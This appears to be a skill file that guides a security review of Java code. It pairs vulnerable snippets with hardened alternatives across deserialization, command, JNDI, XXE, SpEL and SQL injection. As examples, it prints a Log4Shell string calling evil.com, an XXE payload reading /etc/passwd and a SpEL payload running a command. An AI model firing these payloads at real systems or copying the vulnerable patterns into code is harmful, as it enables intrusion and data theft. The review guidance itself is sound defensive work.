---
name: java-security-review
description: >
  Review Java source code for security vulnerabilities including ObjectInputStream
  deserialization, Runtime.exec command injection, JNDI injection (Log4Shell pattern),
  DocumentBuilderFactory XXE, Spring Expression Language injection, JDBC string
  concatenation SQL injection, and reflection abuse.
  Use when reviewing Java source code for security vulnerabilities.
---

# Java Security Review

## Purpose

Systematically identify security vulnerabilities in Java codebases by examining deserialization
chains, command execution sinks, JNDI lookups, XML processing, expression language evaluation,
database query construction, and unsafe reflection usage. Covers Java SE, Jakarta EE, and
common frameworks such as Spring and Apache libraries.

## Prerequisites

- Access to the target Java source code and build configuration (pom.xml / build.gradle)
- Familiarity with Java standard library security-sensitive classes
- Understanding of Java serialization mechanics and gadget chains
- Knowledge of the project's dependency tree for known vulnerable libraries
- Awareness of the target Java version (8, 11, 17, 21) and its security defaults

## Core Workflow

### Phase 1: Inventory and Attack Surface Mapping

1. Identify all entry points: servlets, JAX-RS endpoints, Spring MVC controllers, RMI interfaces
2. Map data flow from HTTP parameters, headers, and request body to processing logic
3. Catalog dependencies in `pom.xml` / `build.gradle` for libraries with known CVEs
4. Check for commons-collections, Log4j, Jackson, XStream, and other libraries with known gadgets
5. Note Java version — older versions have weaker default security settings
6. Review `web.xml`, `application.properties`, and security filter configurations

### Phase 2: Deserialization Vulnerabilities

Java deserialization is one of the most critical vulnerability classes, enabling remote code execution.

**Vulnerable: ObjectInputStream with untrusted data**
```java
// VULNERABLE — deserializing untrusted byte stream
ObjectInputStream ois = new ObjectInputStream(request.getInputStream());
Object obj = ois.readObject(); // RCE via gadget chain

// VULNERABLE — RMI endpoints accept serialized objects by default
Registry registry = LocateRegistry.createRegistry(1099);
registry.bind("Service", remoteObj); // accepts arbitrary serialized data

// VULNERABLE — JMX over RMI
JMXConnectorServer server = JMXConnectorServerFactory.newJMXConnectorServer(url, env, mbs);
```

**Secure alternatives:**
```java
// SECURE — use ObjectInputFilter (Java 9+)
ObjectInputStream ois = new ObjectInputStream(inputStream);
ois.setObjectInputFilter(info -> {
    if (info.serialClass() != null &&
        !info.serialClass().getName().startsWith("com.myapp.model.")) {
        return ObjectInputFilter.Status.REJECTED;
    }
    return ObjectInputFilter.Status.ALLOWED;
});

// SECURE — use JSON instead of Java serialization
ObjectMapper mapper = new ObjectMapper();
MyDTO dto = mapper.readValue(request.getInputStream(), MyDTO.class);

// SECURE — global deserialization filter (Java 9+)
// Set via -Djdk.serialFilter=!* or specific allowlist
```

### Phase 3: Command Injection via Runtime.exec and ProcessBuilder

**Vulnerable patterns:**
```java
// VULNERABLE — Runtime.exec with string (uses shell tokenization)
String cmd = "nslookup " + userInput;
Runtime.getRuntime().exec(cmd);

// VULNERABLE — ProcessBuilder with shell
ProcessBuilder pb = new ProcessBuilder("sh", "-c", "ping " + hostname);
pb.start();

// VULNERABLE — Apache Commons Exec with user input
CommandLine cmdLine = CommandLine.parse("convert " + filename + " output.png");
new DefaultExecutor().execute(cmdLine);
```

**Secure alternatives:**
```java
// SECURE — use array form to avoid shell interpretation
Runtime.getRuntime().exec(new String[]{"nslookup", userInput});

// SECURE — ProcessBuilder with explicit argument list
ProcessBuilder pb = new ProcessBuilder("ping", "-c", "1", hostname);
pb.start();

// SECURE — validate input against allowlist
if (!hostname.matches("[a-zA-Z0-9.-]+")) {
    throw new IllegalArgumentException("Invalid hostname");
}
```

### Phase 4: JNDI Injection (Log4Shell Pattern)

**Vulnerable: JNDI lookup with user-controlled input**
```java
// VULNERABLE — direct JNDI lookup with user input
InitialContext ctx = new InitialContext();
ctx.lookup("ldap://" + userInput + "/exploit"); // loads remote class

// VULNERABLE — Log4j2 < 2.17.0 message lookup
logger.info("User login: {}", username);
// Attacker sends username: ${jndi:ldap://evil.com/a}
// Log4j resolves the JNDI reference

// VULNERABLE — Spring Cloud Function SpEL via routing header
// spring.cloud.function.routing-expression header processed as SpEL
```

**Secure alternatives:**
```java
// SECURE — disable JNDI lookups in Log4j2 configuration
// Set system property: -Dlog4j2.formatMsgNoLookups=true
// Or upgrade to Log4j 2.17.1+

// SECURE — restrict JNDI protocols
System.setProperty("com.sun.jndi.ldap.object.trustURLCodebase", "false");
System.setProperty("com.sun.jndi.rmi.object.trustURLCodebase", "false");

// SECURE — use parameterized logging (still vulnerable in old Log4j)
logger.info("User login: {}", sanitize(username));
```

### Phase 5: XML External Entity (XXE) Injection

**Vulnerable: Default XML parser configurations**
```java
// VULNERABLE — DocumentBuilderFactory default allows XXE
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
Document doc = db.parse(request.getInputStream());
// Attacker sends: <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>

// VULNERABLE — SAXParser default
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(inputStream, handler);

// VULNERABLE — XMLInputFactory (StAX)
XMLInputFactory xif = XMLInputFactory.newInstance();
XMLStreamReader reader = xif.createXMLStreamReader(inputStream);
```

**Secure alternatives:**
```java
// SECURE — disable DTDs and external entities
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
dbf.setXIncludeAware(false);
dbf.setExpandEntityReferences(false);

// SECURE — StAX hardened
XMLInputFactory xif = XMLInputFactory.newInstance();
xif.setProperty(XMLInputFactory.IS_SUPPORTING_EXTERNAL_ENTITIES, false);
xif.setProperty(XMLInputFactory.SUPPORT_DTD, false);
```

### Phase 6: Spring Expression Language (SpEL) Injection

**Vulnerable patterns:**
```java
// VULNERABLE — SpEL evaluation of user input
ExpressionParser parser = new SpelExpressionParser();
Expression exp = parser.parseExpression(userInput); // RCE
Object result = exp.getValue();
// Attacker: T(java.lang.Runtime).getRuntime().exec('id')

// VULNERABLE — @Value annotation with user-controlled property
@Value("#{${user.expression}}")
private String value;

// VULNERABLE — Spring Data @Query with SpEL
@Query("SELECT u FROM User u WHERE u.name = ?#{#name}")
// If #name is not properly handled
```

**Secure alternatives:**
```java
// SECURE — use SimpleEvaluationContext (restricts type references)
ExpressionParser parser = new SpelExpressionParser();
SimpleEvaluationContext context = SimpleEvaluationContext
    .forReadOnlyDataBinding()
    .build();
Expression exp = parser.parseExpression(userInput);
Object result = exp.getValue(context); // no T() or Runtime access

// SECURE — never evaluate user input as SpEL
// Use parameterized queries and explicit logic instead
```

### Phase 7: JDBC SQL Injection and Reflection Abuse

**JDBC string concatenation:**
```java
// VULNERABLE — string concatenation in SQL
String query = "SELECT * FROM users WHERE name = '" + username + "'";
Statement stmt = connection.createStatement();
ResultSet rs = stmt.executeQuery(query); // SQL injection

// VULNERABLE — String.format in queries
String query = String.format("SELECT * FROM users WHERE id = %s", userId);
```

**Secure JDBC:**
```java
// SECURE — PreparedStatement with parameterized queries
String query = "SELECT * FROM users WHERE name = ?";
PreparedStatement pstmt = connection.prepareStatement(query);
pstmt.setString(1, username);
ResultSet rs = pstmt.executeQuery();
```

**Reflection abuse:**
```java
// VULNERABLE — user-controlled class loading
Class<?> clazz = Class.forName(request.getParameter("class"));
Object obj = clazz.getDeclaredConstructor().newInstance();

// VULNERABLE — user-controlled method invocation
Method method = obj.getClass().getMethod(request.getParameter("method"));
method.invoke(obj);
```

**Secure alternatives:**
```java
// SECURE — allowlist of permitted classes
Map<String, Class<?>> allowed = Map.of(
    "user", UserService.class,
    "order", OrderService.class
);
Class<?> clazz = allowed.get(request.getParameter("class"));
if (clazz == null) throw new SecurityException("Unauthorized class");
```

## Quick Reference

| Vulnerability Class     | Dangerous Pattern                          | Secure Alternative                          |
|------------------------|--------------------------------------------|---------------------------------------------|
| Deserialization        | `ObjectInputStream.readObject()`           | `ObjectInputFilter`, JSON, allowlisting     |
| Command Injection      | `Runtime.exec(string)`                     | `Runtime.exec(String[])`, input validation  |
| JNDI Injection         | `InitialContext.lookup(userInput)`          | Disable remote class loading, upgrade Log4j |
| XXE                    | Default `DocumentBuilderFactory`           | Disable DTDs and external entities          |
| SpEL Injection         | `parser.parseExpression(userInput)`        | `SimpleEvaluationContext`, avoid user SpEL  |
| SQL Injection          | String concatenation in JDBC queries       | `PreparedStatement` with `?` parameters     |
| Reflection Abuse       | `Class.forName(userInput)`                 | Allowlist of permitted classes              |

## Constraints

- This skill covers static source code analysis only — not runtime testing or bytecode analysis
- Deserialization gadget chain exploitability depends on classpath libraries — check all dependencies
- JNDI injection mitigations vary significantly across Java versions (8u191+, 11, 17)
- XXE settings are parser-specific — each XML library needs separate hardening
- Spring Security configurations should be reviewed in conjunction with this skill
- Annotation-based configurations (@Value, @Query) can hide injection points — search annotations thoroughly
- Kotlin running on JVM shares all Java vulnerability classes — apply the same patterns
